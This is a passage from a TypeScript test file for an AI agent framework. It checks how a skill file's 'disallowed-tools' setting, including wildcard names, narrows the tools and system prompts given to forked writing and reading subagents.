      expect(w.got.map((g) => ["skill_file", "report_stuck"].map((n) => g.tools.includes(n)))).toEqual([[true, false], [true, true], [false, false], [false, false], [true, true]]);
      expect([w.got[3]!.told, w.reads]).toEqual([["Unknown tool: skill_file"], 0]);
    }
  });

  it("loop round skill file: a writing subagent of a fork skill is not told of the tools a name ending in * takes away", async () => {
    for (const [taken, left] of [["skill*", NAMES], ["read*", ["find_files", "search_files", "write_file", "edit_file", "skill_file"]]] as const) {
      const w = await forkRound(`${FORK}disallowed-tools: ["${taken}"]\n`, [reply("deployed"), reply("done")]);
      expect(w.got[0]!.tools).toEqual(left);
      expect(w.got[0]!.system).toBe(writerPrompt(w.work("t2"), [...left]));
    }
  });

  it("loop round skill file: a writing subagent whose skill takes every tool away, and a round whose skill does, are told of none", async () => {
    for (const [front, id, answers] of [[FORK, "t2", [reply("deployed"), reply("done")]], ["", "t1", [reply("done")]]] as const) {
      const w = await forkRound(`${front}disallowed-tools: ["*"]\n`, [...answers]);
      const lines = writerPrompt(w.work(id), ["read_file"]).split("\n");
      expect([w.got[0]!.tools, w.got[0]!.system.split("\n")]).toEqual([[], [...lines.slice(0, 2), ...lines.slice(3)]]);
    }
  });

  // A fork skill the user typed in the window, its subagent the lead's own.
  it("loop round skill file: outside a round no fork skill's subagent has it; a reader's instructions change only for tools its skill took away", async () => {
    const today = "You can only read, with read_file, find_files and search_files. Call them directly.";
    for (const [front, tools, line] of [
      ["", READS, today],
      ['disallowed-tools: [Write, "skill*", tool_search]\n', READS, today],
      ["disallowed-tools: [Read]\n", ["find_files", "search_files"], told("find_files", "search_files")],
      ['disallowed-tools: ["*"]\n', [], undefined],
    ] as const) {
      const r = recorder(reply("seen"), reply("found"));
      const w = await skilled({ worker: r.worker, system: (project) => `${subagentPrompt(project)}\n\nBe kind.` });
      skillIn(skillsOf(w.project), "deploy", "the skill's reference", `${EXPLORE}${front}`);
      const registry = await w.open();
      const context = () => ({ sessionId: "s1", projectDir: w.project, cwd: w.project, effort: "", gate: w.gate, executor: new LocalExecutor(), where: "host" as const, timeout: 1_000, fork: { tasks: w.tasks, wait: true } });
      const typed = skillTool({ registry, uses: new Map(), active: new Set(), context, takeAway: () => {}, note: () => {} }).typed(registry.lookup("deploy")!, "");
      expect(await typed.run()).toMatchObject({ text: "seen" });
      await w.tasks.start("look", { background: false }).done; // as delegate starts one
      expect(r.got.map((g) => g.tools)).toEqual([tools, READS]);
      expect(r.got.map((g) => g.system)).toEqual([line, today].map((l) => `${readerPrompt(w.project, l)}\n\nBe kind.`));
    }
  });
});
